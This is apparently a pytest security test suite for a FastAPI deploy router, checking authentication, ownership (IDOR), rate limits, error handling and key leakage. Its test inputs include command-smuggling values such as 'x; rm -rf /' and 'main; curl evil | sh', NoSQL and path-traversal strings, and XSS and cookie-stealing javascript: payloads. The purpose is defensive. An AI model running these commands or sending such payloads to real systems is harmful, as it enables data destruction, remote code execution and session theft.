"""Integration + security tests for routers/aurem_deploy.py.

Real: FastAPI routing, current_dev (JWT), check_permission (team RBAC), the rate
limiter, services/aurem_deploy_service.py and services/aurem_deploy_client.py.
Faked: the deployer (a stateful httpx.MockTransport) and Mongo (mongomock behind
an async facade). No network, no real deploy.
"""
from __future__ import annotations

import asyncio
import json
import logging
import os
import time

import httpx
import jwt
import pytest
from fastapi import FastAPI

# cto_services.auth refuses to import without a JWT secret. The tests below patch the module's
# secret to their own value, so any non-empty placeholder is enough to import it.
os.environ.setdefault("JWT_SECRET", "route-test-import-placeholder-xxxxxxxx")

from cto_services import auth as auth_mod
from cto_services import db as db_mod
from services import aurem_deploy_client as client
from services import rate_limiter
from services import team_permissions as tp
from tests._aio_mongomock import AsyncMongoDB

KEY = "adk_ROUTE_TEST_KEY_1a2b3c4d5e6f"
SECRET = "route-test-jwt-secret-xxxxxxxxxxxxxxxx"
SHA = "d" * 40


class FakeDeployerServer:
    """A tiny stateful stand-in for aurem-deployer's REST API."""

    def __init__(self):
        self.requests: list[httpx.Request] = []
        self.projects: dict[str, dict] = {}
        self.deploys: dict[str, dict] = {}
        self.n = 0
        self.trigger_status = 202
        self.trigger_body: str | None = None
        self.trigger_raises: Exception | None = None
        self.get_deploy_403 = False
        self.get_deploy_raises: Exception | None = None
        self.project_extra: dict = {}

    def calls(self, method: str, path_prefix: str) -> list[httpx.Request]:
        return [r for r in self.requests if r.method == method and r.url.path.startswith(path_prefix)]

    def set_deploy(self, deploy_id: str, **fields):
        self.deploys[deploy_id].update(fields)

    def __call__(self, req: httpx.Request) -> httpx.Response:
        self.requests.append(req)
        path, method = req.url.path, req.method
        body = json.loads(req.content) if req.content else {}
        if path == "/health":
            return httpx.Response(200, json={"ok": True})
        if path == "/projects" and method == "GET":
            return httpx.Response(200, json=list(self.projects.values()))
        if path == "/projects" and method == "POST":
            self.n += 1
            pid = f"dp_{self.n}"
            self.projects[pid] = {"id": pid, **body, "org_id": "org_ora"}
            return httpx.Response(201, json=self.projects[pid])
        parts = path.strip("/").split("/")
        if parts[0] == "projects" and len(parts) == 2 and method == "GET":
            row = self.projects.get(parts[1])
            return httpx.Response(200, json={**row, **self.project_extra}) if row else httpx.Response(404, json={})
        if parts[0] == "projects" and len(parts) == 3 and parts[2] == "deploy" and method == "POST":
            if self.trigger_raises:
                raise self.trigger_raises
            if self.trigger_status != 202:
                return httpx.Response(self.trigger_status, text=self.trigger_body or "error")
            self.n += 1
            did = f"dep_{self.n}"
            self.deploys[did] = {"status": "queued", "sha": SHA, "steps": [], "project": parts[1]}
            return httpx.Response(202, json={"deploy_id": did})
        if parts[0] == "projects" and len(parts) == 3 and parts[2] == "deploys" and method == "GET":
            return httpx.Response(200, json=[{"id": k, **v} for k, v in self.deploys.items() if v["project"] == parts[1]])
        if parts[0] == "deploy" and len(parts) == 2 and method == "GET":
            if self.get_deploy_raises:
                raise self.get_deploy_raises
            if self.get_deploy_403:
                return httpx.Response(403, json={"error": "forbidden"})
            row = self.deploys.get(parts[1])
            return httpx.Response(200, json=row) if row else httpx.Response(404, json={})
        return httpx.Response(404, json={})


def _token(uid: str) -> dict:
    t = jwt.encode({"user_id": uid, "exp": int(time.time()) + 3600, "iat": int(time.time()) - 5}, SECRET, "HS256")
    return {"Authorization": f"Bearer {t}"}


@pytest.fixture
def world(monkeypatch):
    db = AsyncMongoDB("routes")
    monkeypatch.setattr(auth_mod, "JWT_SECRET", SECRET)
    monkeypatch.setattr(db_mod, "_db", db)
    monkeypatch.setenv("AUREM_DEPLOY_API_KEY", KEY)
    monkeypatch.setenv("AUREM_DEPLOY_API_URL", "http://deployer.test")
    monkeypatch.setattr(rate_limiter, "_ENABLED", True)
    rate_limiter._buckets.clear()
    server = FakeDeployerServer()
    monkeypatch.setattr(client, "_TRANSPORT", httpx.MockTransport(server))

    async def _no_sleep(_):
        return None

    monkeypatch.setattr(client.asyncio, "sleep", _no_sleep)

    from routers.aurem_deploy import router

    app = FastAPI()
    app.include_router(router, prefix="/api/aurem-dev")
    app.include_router(router, prefix="/api")

    class W:
        pass

    w = W()
    w.db, w.server, w.app = db, server, app
    return w


async def _seed(w, uid="u_a", pid="p_a", owner="acme", repo="app", **extra):
    await w.db.dev_users.insert_one({"user_id": uid, "email": f"{uid}@x.test", "tier": "free"})
    await w.db.cto_projects.insert_one(
        {"project_id": pid, "user_id": uid, "github_owner": owner, "github_repo": repo, "branch": "main", **extra})


def _http(w):
    return httpx.AsyncClient(transport=httpx.ASGITransport(app=w.app), base_url="http://t")


DEPLOY = "/api/aurem-dev/projects/{pid}/deploy"
LIST = "/api/aurem-dev/projects/{pid}/deploys"
DETAIL = "/api/aurem-dev/projects/{pid}/deploy/{did}"


# ═════════════ happy path ═════════════
async def test_deploy_links_triggers_and_returns_queued(world):
    await _seed(world)
    async with _http(world) as http:
        r = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
    assert r.status_code == 202, r.text
    body = r.json()
    assert body["ok"] is True and body["status"] == "queued" and body["created"] is True
    assert body["deploy_id"].startswith("dep_") and body["project_id"] == "p_a"
    created = world.server.calls("POST", "/projects")
    assert [c.url.path for c in created if c.url.path == "/projects"] == ["/projects"]
    proj_body = json.loads(next(c for c in created if c.url.path == "/projects").content)
    assert proj_body == {"name": "ora-p_a", "repo_url": "https://github.com/acme/app", "branch": "main"}
    trig = world.server.calls("POST", "/projects/dp_1/deploy")
    assert len(trig) == 1 and json.loads(trig[0].content) == {}
    assert all(req.headers.get("authorization") == f"Bearer {KEY}" for req in world.server.requests)
    row = await world.db.cto_projects.find_one({"project_id": "p_a"}, {"_id": 0})
    assert row["aurem_deploy_project_id"] == "dp_1" and row["aurem_deploy_org_id"] == "org_ora"
    assert row["deploy_status"] == "queued"


async def test_second_click_returns_the_same_in_flight_deploy(world):
    await _seed(world)
    async with _http(world) as http:
        a = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
        b = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
    assert a.status_code == 202 and b.status_code == 200
    assert a.json()["deploy_id"] == b.json()["deploy_id"] and b.json()["created"] is False
    assert len(world.server.calls("POST", "/projects/dp_1/deploy")) == 1
    assert len([c for c in world.server.requests if c.method == "POST" and c.url.path == "/projects"]) == 1


async def test_status_flow_to_live_with_validated_url_then_no_more_deployer_calls(world):
    await _seed(world)
    async with _http(world) as http:
        did = (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).json()["deploy_id"]
        world.server.set_deploy(did, status="building", steps=[{"name": "clone", "status": "ok"}, {"name": "build", "status": "running"}])
        r1 = await http.get(DETAIL.format(pid="p_a", did=did), headers=_token("u_a"))
        assert r1.json()["status"] == "building" and [s["name"] for s in r1.json()["steps"]] == ["clone", "build"]
        world.server.set_deploy(did, status="green")
        world.server.project_extra = {"domain": "shop.auremcto.com"}
        r2 = await http.get(DETAIL.format(pid="p_a", did=did), headers=_token("u_a"))
        assert r2.json()["status"] == "live" and r2.json()["live_url"] == "https://shop.auremcto.com"
        n = len(world.server.requests)
        r3 = await http.get(DETAIL.format(pid="p_a", did=did), headers=_token("u_a"))
        assert r3.json()["status"] == "live" and len(world.server.requests) == n
    row = await world.db.cto_projects.find_one({"project_id": "p_a"}, {"_id": 0})
    assert row["live_url"] == "https://shop.auremcto.com" and row["deploy_status"] == "live"


async def test_list_returns_only_this_projects_records_newest_first(world):
    await _seed(world)
    await world.db.cto_projects.insert_one(
        {"project_id": "p_a2", "user_id": "u_a", "github_owner": "acme", "github_repo": "other", "branch": "main"})
    async with _http(world) as http:
        first = (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).json()["deploy_id"]
        await world.db.aurem_deploys.update_one({"deploy_id": first}, {"$set": {"status": "live"}})
        second = (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).json()["deploy_id"]
        other = (await http.post(DEPLOY.format(pid="p_a2"), headers=_token("u_a"))).json()["deploy_id"]
        r = await http.get(LIST.format(pid="p_a"), headers=_token("u_a"))
    ids = [d["deploy_id"] for d in r.json()["deploys"]]
    assert ids == [second, first] and other not in ids
    assert all("user_id" not in d and "aurem_deploy_project_id" not in d for d in r.json()["deploys"])


async def test_both_url_doors_reach_the_same_handlers(world):
    await _seed(world)
    async with _http(world) as http:
        a = await http.post("/api/projects/p_a/deploy", headers=_token("u_a"))
        b = await http.post("/api/aurem-dev/projects/p_a/deploy", headers=_token("u_a"))
        c = await http.get("/api/projects/p_a/deploys", headers=_token("u_a"))
    assert a.status_code == 202 and b.status_code == 200 and a.json()["deploy_id"] == b.json()["deploy_id"]
    assert c.status_code == 200 and len(c.json()["deploys"]) == 1


def test_routes_are_in_the_openapi_schema(world):
    paths = world.app.openapi()["paths"]
    for door in ("/api/aurem-dev", "/api"):
        assert "post" in paths[f"{door}/projects/{{project_id}}/deploy"]
        assert "get" in paths[f"{door}/projects/{{project_id}}/deploys"]
        assert "get" in paths[f"{door}/projects/{{project_id}}/deploy/{{deploy_id}}"]


def test_main_app_mounts_the_deploy_routes():
    try:
        from main import (
            app,  # the real application; needs the full backend dependency set
        )
    except Exception as exc:  # noqa: BLE001 pragma: no cover - an environment without the full dependency set can fail any way
        pytest.skip(f"main.py not importable in this environment: {type(exc).__name__}")
    mounted = {getattr(r, "path", "") for r in app.routes}
    for door in ("/api/aurem-dev", "/api"):
        assert f"{door}/projects/{{project_id}}/deploy" in mounted
        assert f"{door}/projects/{{project_id}}/deploys" in mounted
        assert f"{door}/projects/{{project_id}}/deploy/{{deploy_id}}" in mounted


# ═════════════ auth, ownership (IDOR) ═════════════
@pytest.mark.parametrize("headers", [{}, {"Authorization": "Bearer nope"}, {"Authorization": "Basic abc"}, {"Authorization": "Bearer"}])
async def test_unauthenticated_is_401_and_nothing_leaves_the_server(world, headers):
    await _seed(world)
    async with _http(world) as http:
        for method, url in (("post", DEPLOY.format(pid="p_a")), ("get", LIST.format(pid="p_a")),
                            ("get", DETAIL.format(pid="p_a", did="dep_1"))):
            r = await getattr(http, method)(url, headers=headers)
            assert r.status_code == 401
    assert world.server.requests == []


async def test_expired_token_is_401(world):
    await _seed(world)
    t = jwt.encode({"user_id": "u_a", "exp": int(time.time()) - 10}, SECRET, "HS256")
    async with _http(world) as http:
        r = await http.post(DEPLOY.format(pid="p_a"), headers={"Authorization": f"Bearer {t}"})
    assert r.status_code == 401 and world.server.requests == []


async def test_idor_user_b_cannot_deploy_list_or_read_user_as_project(world):
    await _seed(world)
    await _seed(world, uid="u_b", pid="p_b", repo="b")
    async with _http(world) as http:
        did = (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).json()["deploy_id"]
        before = len(world.server.requests)
        for method, url in (("post", DEPLOY.format(pid="p_a")), ("get", LIST.format(pid="p_a")),
                            ("get", DETAIL.format(pid="p_a", did=did))):
            r = await getattr(http, method)(url, headers=_token("u_b"))
            assert r.status_code == 403, (method, url, r.text)
        assert len(world.server.requests) == before  # the deployer was never called for B
    assert await world.db.aurem_deploys.count_documents({"project_id": "p_a"}) == 1


async def test_idor_deploy_id_must_belong_to_the_url_project(world):
    await _seed(world)
    await _seed(world, uid="u_b", pid="p_b", repo="b")
    await world.db.cto_projects.insert_one(
        {"project_id": "p_a2", "user_id": "u_a", "github_owner": "acme", "github_repo": "two", "branch": "main"})
    async with _http(world) as http:
        did = (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).json()["deploy_id"]
        before = len(world.server.requests)
        # B's own project + A's deploy id; A's other project + A's deploy id
        assert (await http.get(DETAIL.format(pid="p_b", did=did), headers=_token("u_b"))).status_code == 403
        assert (await http.get(DETAIL.format(pid="p_a2", did=did), headers=_token("u_a"))).status_code == 403
        assert len(world.server.requests) == before


async def test_unknown_project_and_foreign_project_give_the_same_answer(world):
    await _seed(world)
    await _seed(world, uid="u_b", pid="p_b", repo="b")
    async with _http(world) as http:
        foreign = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_b"))
        missing = await http.post(DEPLOY.format(pid="p_nope"), headers=_token("u_b"))
    assert foreign.status_code == missing.status_code == 403
    assert foreign.json() == missing.json()  # no way to tell "exists" from "does not exist"


@pytest.mark.parametrize("pid", ["$ne", "%7B%22%24ne%22%3A%22%22%7D", "..%2Fadmin", "p_a%00", "p%20a", "%C3%A9", "x" * 200, "p_a'", "{$gt:''}"])
async def test_odd_project_ids_never_match_and_never_reach_the_deployer(world, pid):
    await _seed(world)
    async with _http(world) as http:
        for method, url in (("post", f"/api/aurem-dev/projects/{pid}/deploy"), ("get", f"/api/aurem-dev/projects/{pid}/deploys"),
                            ("get", f"/api/aurem-dev/projects/{pid}/deploy/dep_1")):
            r = await getattr(http, method)(url, headers=_token("u_a"))
            assert r.status_code in (403, 404), (url, r.status_code)
    assert world.server.requests == []


@pytest.mark.parametrize("did", ["$ne", "%7B%22%24gt%22%3A%22%22%7D", "..%2Fx", "dep_1%00", "x" * 300, "d e"])
async def test_odd_deploy_ids_never_match(world, did):
    await _seed(world)
    async with _http(world) as http:
        await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
        before = len(world.server.requests)
        r = await http.get(f"/api/aurem-dev/projects/p_a/deploy/{did}", headers=_token("u_a"))
    assert r.status_code in (403, 404) and len(world.server.requests) == before


async def test_team_member_with_read_only_can_view_but_not_deploy(world):
    await _seed(world)
    await world.db.dev_users.insert_one({"user_id": "u_v", "email": "v@x.test", "tier": "free"})
    await world.db.team_members.insert_one({
        "user_id": "u_v", "owner_id": "u_a", "status": "active", "role_label": "viewer",
        "permissions": tp.preset_matrix("viewer"), "member_id": "m1"})
    async with _http(world) as http:
        owner = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
        denied = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_v"))
        seen = await http.get(LIST.format(pid="p_a"), headers=_token("u_v"))
    assert owner.status_code == 202
    assert denied.status_code == 403 and denied.json()["detail"]["error"] == "permission_denied"
    assert seen.status_code == 200 and len(seen.json()["deploys"]) == 1


async def test_team_member_with_write_acts_on_the_owners_project(world):
    await _seed(world)
    await world.db.dev_users.insert_one({"user_id": "u_e", "email": "e@x.test", "tier": "free"})
    await world.db.team_members.insert_one({
        "user_id": "u_e", "owner_id": "u_a", "status": "active", "role_label": "editor",
        "permissions": tp.preset_matrix("editor"), "member_id": "m2"})
    async with _http(world) as http:
        r = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_e"))
    assert r.status_code == 202
    rec = await world.db.aurem_deploys.find_one({"project_id": "p_a"}, {"_id": 0})
    assert rec["user_id"] == "u_a"  # stored under the account, not the member


# ═════════════ configuration ═════════════
async def test_missing_key_is_503_for_the_owner_but_403_for_everyone_else(world, monkeypatch):
    await _seed(world)
    await _seed(world, uid="u_b", pid="p_b", repo="b")
    await world.db.aurem_deploys.insert_one(  # a real record, so the detail route reaches the config check
        {"deploy_id": "dep_1", "project_id": "p_a", "user_id": "u_a", "aurem_deploy_project_id": "dp_1",
         "status": "queued", "created_at": time.time(), "updated_at": time.time()})
    monkeypatch.delenv("AUREM_DEPLOY_API_KEY")
    async with _http(world) as http:
        for method, url in (("post", DEPLOY.format(pid="p_a")), ("get", LIST.format(pid="p_a")),
                            ("get", DETAIL.format(pid="p_a", did="dep_1"))):
            assert (await getattr(http, method)(url, headers=_token("u_a"))).status_code == 503
            assert (await getattr(http, method)(url, headers=_token("u_b"))).status_code == 403
    assert world.server.requests == []


async def test_bad_base_url_is_503_not_a_crash(world, monkeypatch):
    await _seed(world)
    monkeypatch.setenv("AUREM_DEPLOY_API_URL", "ftp://nope")
    async with _http(world) as http:
        r = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
    assert r.status_code == 503 and "ftp" not in r.text


# ═════════════ input handling ═════════════
async def test_client_cannot_inject_body_fields_or_pick_another_project(world):
    await _seed(world)
    await _seed(world, uid="u_b", pid="p_b", repo="b")
    evil = {"sha": "x; rm -rf /", "bypass_ci_gate": True, "cutover": True, "project_id": "p_b", "user_id": "u_b",
            "branch": "evil", "repo_url": "https://evil.io/x", "$set": {"user_id": "u_a"}}
    async with _http(world) as http:
        r = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"), json=evil)
    assert r.status_code == 202
    for req in world.server.requests:
        raw = req.content.decode() if req.content else ""
        assert "bypass_ci_gate" not in raw and "cutover" not in raw and "evil" not in raw
    assert json.loads(world.server.calls("POST", "/projects/dp_1/deploy")[0].content) == {}
    rec = await world.db.aurem_deploys.find_one({}, {"_id": 0})
    assert rec["project_id"] == "p_a" and rec["user_id"] == "u_a"
    assert (await world.db.cto_projects.find_one({"project_id": "p_b"}, {"_id": 0})).get("aurem_deploy_project_id") is None


@pytest.mark.parametrize("owner,repo,branch", [("a/b", "app", "main"), ("acme", "x?y=1", "main"),
                                               ("acme", "app", "main; curl evil | sh"), ("acme", "..", "main"),
                                               ("evil.io/acme", "app", "main"), ("acme", "app", "--upload-pack=x")])
async def test_repo_that_fails_validation_is_422_and_never_sent(world, owner, repo, branch):
    await _seed(world, owner=owner, repo=repo)
    await world.db.cto_projects.update_one({"project_id": "p_a"}, {"$set": {"branch": branch}})
    async with _http(world) as http:
        r = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
    assert r.status_code == 422
    assert world.server.calls("POST", "/projects") == []


# ═════════════ races, rate limits ═════════════
async def test_many_simultaneous_clicks_create_one_project_and_one_deploy(world):
    await _seed(world)
    async with _http(world) as http:
        rs = await asyncio.gather(*[http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a")) for _ in range(3)])
    assert sorted(r.status_code for r in rs) == [200, 200, 202]
    assert len({r.json()["deploy_id"] for r in rs}) == 1
    assert len([c for c in world.server.requests if c.method == "POST" and c.url.path == "/projects"]) == 1
    assert len(world.server.calls("POST", "/projects/dp_1/deploy")) == 1
    assert await world.db.aurem_deploys.count_documents({"project_id": "p_a"}) == 1


async def test_rate_limit_is_per_user_and_project_and_not_bypassed_by_door_or_headers(world):
    from routers import aurem_deploy as r

    await _seed(world)
    await _seed(world, uid="u_b", pid="p_b", repo="b")
    n = r.DEPLOY_RATE_PER_MIN
    async with _http(world) as http:
        codes = []
        for i in range(n + 2):
            url = ("/api" if i % 2 else "/api/aurem-dev") + "/projects/p_a/deploy"
            resp = await http.post(url, headers={**_token("u_a"), "X-Forwarded-For": f"10.0.0.{i}"})
            codes.append(resp.status_code)
        other = await http.post(DEPLOY.format(pid="p_b"), headers=_token("u_b"))
    assert codes[:n] == [202] + [200] * (n - 1) and codes[n:] == [429, 429]
    assert other.status_code == 202  # a different user/project has its own budget


async def test_rate_limit_does_not_burn_a_victims_budget_on_unauthorised_calls(world):
    from routers import aurem_deploy as r

    await _seed(world)
    await _seed(world, uid="u_b", pid="p_b", repo="b")
    async with _http(world) as http:
        for _ in range(r.DEPLOY_RATE_PER_MIN + 3):
            assert (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_b"))).status_code == 403
        ok = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
    assert ok.status_code == 202


async def test_read_routes_are_rate_limited_too(world):
    from routers import aurem_deploy as r

    await _seed(world)
    async with _http(world) as http:
        codes = [(await http.get(LIST.format(pid="p_a"), headers=_token("u_a"))).status_code
                 for _ in range(r.READ_RATE_PER_MIN + 2)]
    assert codes[-1] == 429 and codes[0] == 200


# ═════════════ deployer failures ═════════════
async def test_deployer_5xx_on_trigger_is_502_not_retried_and_stores_nothing(world):
    await _seed(world)
    world.server.trigger_status = 502
    world.server.trigger_body = f"upstream exploded, Bearer {KEY}"
    async with _http(world) as http:
        r = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
        assert r.status_code == 502 and KEY not in r.text and "exploded" not in r.text
        assert len(world.server.calls("POST", "/projects/dp_1/deploy")) == 1
        assert await world.db.aurem_deploys.count_documents({}) == 0
        world.server.trigger_status = 202
        ok = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
    assert ok.status_code == 202


async def test_deployer_unreachable_on_trigger_is_502_and_single_attempt(world):
    await _seed(world)
    world.server.trigger_raises = httpx.ConnectError(f"refused Bearer {KEY}")
    async with _http(world) as http:
        r = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
    assert r.status_code == 502 and KEY not in r.text
    assert len(world.server.calls("POST", "/projects/dp_1/deploy")) == 1


async def test_deployer_403_on_get_deploy_degrades_and_says_so(world, caplog):
    await _seed(world)
    async with _http(world) as http:
        did = (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).json()["deploy_id"]
        world.server.get_deploy_403 = True
        world.server.set_deploy(did, status="building")
        with caplog.at_level(logging.WARNING):
            r = await http.get(DETAIL.format(pid="p_a", did=did), headers=_token("u_a"))
    assert r.status_code == 200 and r.json()["status"] == "building" and r.json()["degraded"] is True
    assert any("deployer gap" in rec.getMessage().lower() for rec in caplog.records)


async def test_deployer_down_while_polling_keeps_last_known_state(world):
    await _seed(world)
    async with _http(world) as http:
        did = (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).json()["deploy_id"]
        world.server.get_deploy_raises = httpx.ConnectError("down")
        r = await http.get(DETAIL.format(pid="p_a", did=did), headers=_token("u_a"))
    assert r.status_code == 200 and r.json()["status"] == "queued" and r.json()["refresh_error"] is True


# ═════════════ untrusted strings ═════════════
async def test_hostile_deployer_strings_are_neutralised_in_the_response(world):
    await _seed(world)
    async with _http(world) as http:
        did = (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).json()["deploy_id"]
        world.server.set_deploy(
            did, status="live", sha="not a sha",
            steps=[{"name": "<img src=x onerror=alert(1)>\x00\x1b[2J" + "n" * 400, "status": "ok"}] + [{"name": "s", "status": "ok"}] * 100,
            live_url="javascript:alert(document.cookie)")
        world.server.project_extra = {"live_url": "https://evil.example.com/x", "domain": "evil.example.com"}
        r = await http.get(DETAIL.format(pid="p_a", did=did), headers=_token("u_a"))
    j = r.json()
    assert j["status"] == "live" and j["live_url"] is None and j["sha"] is None
    assert len(j["steps"]) <= 30 and len(j["steps"][0]["name"]) <= 120
    assert "\x00" not in r.text and "\\u0000" not in r.text and "\\u001b" not in r.text
    assert set(j) == {"ok", "deploy_id", "project_id", "status", "sha", "steps", "live_url", "duration_ms",
                      "created_at", "updated_at", "finished_at", "degraded", "refresh_error"}


# ═════════════ the key never leaks ═════════════
async def test_key_is_in_no_response_body_or_header_and_no_log(world, caplog):
    await _seed(world)
    await _seed(world, uid="u_b", pid="p_b", repo="b")
    texts: list[str] = []
    with caplog.at_level(logging.DEBUG):
        async with _http(world) as http:
            did = None
            for u, pid in (("u_a", "p_a"), ("u_b", "p_a"), ("u_b", "p_b"), ("u_a", "p_nope")):
                r = await http.post(DEPLOY.format(pid=pid), headers=_token(u))
                texts.append(r.text + str(dict(r.headers)))
                if r.status_code == 202 and u == "u_a":
                    did = r.json()["deploy_id"]
            world.server.get_deploy_403 = True
            r = await http.get(DETAIL.format(pid="p_a", did=did), headers=_token("u_a"))
            texts.append(r.text + str(dict(r.headers)))
            world.server.trigger_status = 500
            world.server.trigger_body = KEY
            await world.db.aurem_deploys.update_one({"deploy_id": did}, {"$set": {"status": "live"}})
            r = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
            texts.append(r.text + str(dict(r.headers)))
    assert all(KEY not in t for t in texts)
    assert all(KEY not in rec.getMessage() for rec in caplog.records)
    docs = await world.db.aurem_deploys.find({}).to_list(100)
    projs = await world.db.cto_projects.find({}).to_list(100)
    assert KEY not in json.dumps(docs + projs, default=str)


async def test_rate_limit_budget_is_per_project_for_the_same_user(world):
    from routers import aurem_deploy as r

    await _seed(world)
    await world.db.cto_projects.insert_one(
        {"project_id": "p_a2", "user_id": "u_a", "github_owner": "acme", "github_repo": "two", "branch": "main"})
    async with _http(world) as http:
        for _ in range(r.DEPLOY_RATE_PER_MIN):
            assert (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).status_code in (200, 202)
        assert (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).status_code == 429
        second = await http.post(DEPLOY.format(pid="p_a2"), headers=_token("u_a"))
    assert second.status_code == 202


async def test_unexpected_exception_is_a_generic_500_and_never_logs_its_text(world, monkeypatch, caplog):
    from services import aurem_deploy_service as svc

    await _seed(world)

    async def boom(*_a, **_k):
        raise RuntimeError(f"unexpected, Authorization: Bearer {KEY}")

    monkeypatch.setattr(svc, "start_deploy", boom)
    with caplog.at_level(logging.DEBUG):
        async with _http(world) as http:
            r = await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))
    assert r.status_code == 500 and KEY not in r.text and "unexpected" not in r.text
    assert all(KEY not in rec.getMessage() and not rec.exc_info for rec in caplog.records)
    assert any("RuntimeError" in rec.getMessage() for rec in caplog.records)


async def test_unexpected_exception_while_reading_a_deploy_is_a_generic_500(world, monkeypatch, caplog):
    from services import aurem_deploy_service as svc

    await _seed(world)
    async with _http(world) as http:
        did = (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).json()["deploy_id"]

        async def boom(*_a, **_k):
            raise RuntimeError(f"unexpected {KEY}")

        monkeypatch.setattr(svc, "refresh_deploy", boom)
        with caplog.at_level(logging.DEBUG):
            r = await http.get(DETAIL.format(pid="p_a", did=did), headers=_token("u_a"))
    assert r.status_code == 500 and KEY not in r.text
    assert all(KEY not in rec.getMessage() and not rec.exc_info for rec in caplog.records)


@pytest.mark.parametrize("method", ["put", "patch", "delete"])
async def test_wrong_http_methods_are_405_and_do_nothing(world, method):
    await _seed(world)
    async with _http(world) as http:
        did = (await http.post(DEPLOY.format(pid="p_a"), headers=_token("u_a"))).json()["deploy_id"]
        before = len(world.server.requests)
        for url in (DEPLOY.format(pid="p_a"), LIST.format(pid="p_a"), DETAIL.format(pid="p_a", did=did)):
            r = await http.request(method.upper(), url, headers=_token("u_a"))
            assert r.status_code == 405
    assert len(world.server.requests) == before
    assert await world.db.aurem_deploys.count_documents({}) == 1


async def test_the_other_door_gives_a_stranger_no_extra_access(world):
    await _seed(world)
    await _seed(world, uid="u_b", pid="p_b", repo="b")
    async with _http(world) as http:
        did = (await http.post("/api/projects/p_a/deploy", headers=_token("u_a"))).json()["deploy_id"]
        for url in (f"/api/projects/p_a/deploy/{did}", "/api/projects/p_a/deploys",
                    f"/api/aurem-dev/projects/p_a/deploy/{did}", "/api/aurem-dev/projects/p_a/deploys"):
            assert (await http.get(url, headers=_token("u_b"))).status_code == 403
        for url in ("/api/projects/p_a/deploy", "/api/aurem-dev/projects/p_a/deploy"):
            assert (await http.post(url, headers=_token("u_b"))).status_code == 403
    assert len(world.server.calls("POST", "/projects/dp_1/deploy")) == 1
